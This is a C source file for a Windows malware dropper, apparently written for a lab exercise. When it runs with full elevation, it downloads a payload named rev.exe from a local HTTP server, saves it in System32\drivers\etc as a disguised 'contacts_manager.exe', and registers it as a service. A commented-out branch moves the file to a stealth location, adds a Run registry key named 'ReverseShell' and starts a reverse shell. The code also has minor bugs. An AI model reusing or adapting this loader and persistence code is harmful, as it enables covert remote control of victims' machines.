#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

#include "service.c"

wchar_t destFileLocation[MAX_PATH];
const char* payloadUrl = "http://192.168.56.1:8000/rev.exe";


TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;

void setProcessElevationType(){
    HANDLE hProcToken;

    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hProcToken);
    DWORD returnLenght = 0;
    GetTokenInformation(hProcToken, TokenElevationType, &elevationType, sizeof(elevationType), &returnLenght);
}

void moveFileToStealthLocation(char *currentPath){

    wchar_t wcCurrentPath[MAX_PATH];
    size_t convertedChars = 0;
    mbstowcs_s(&convertedChars, wcCurrentPath, MAX_PATH, currentPath, _TRUNCATE);
    _wrename(wcCurrentPath, destFileLocation);
}

void downloadPayloadService(char* dest){
    if(S_OK == URLDownloadToFile(NULL, payloadUrl, dest, 0, NULL)) {
        return EXIT_SUCCESS;
    } else {
        return EXIT_FAILURE;
    }
}

int main(int argc, char** argv)
{
    setProcessElevationType();
    if (elevationType == TokenElevationTypeFull) {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\System32\\drivers\\etc\\contacts_manager.exe";
        swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        const char mbsDestFileLocation[MAX_PATH];
        size_t convertedChars = 0;
        wcstombs_s(&convertedChars, mbsDestFileLocation, MAX_PATH, destFileLocation, _TRUNCATE);
        downloadPayloadService(mbsDestFileLocation);
        createService(mbsDestFileLocation);
    } 
    // else {
        // const wchar_t* windir = _wgetenv(L"WINDIR");
        // const wchar_t* destLoc = L"\\Users\\lab\\Contacts\\contacts.exe";
        // swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        // moveFileToStealthLocation(argv[0]);
        // addValueToRegistry(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "ReverseShell", destFileLocation);
        // startReverseShell();
    // }

    return 0;
}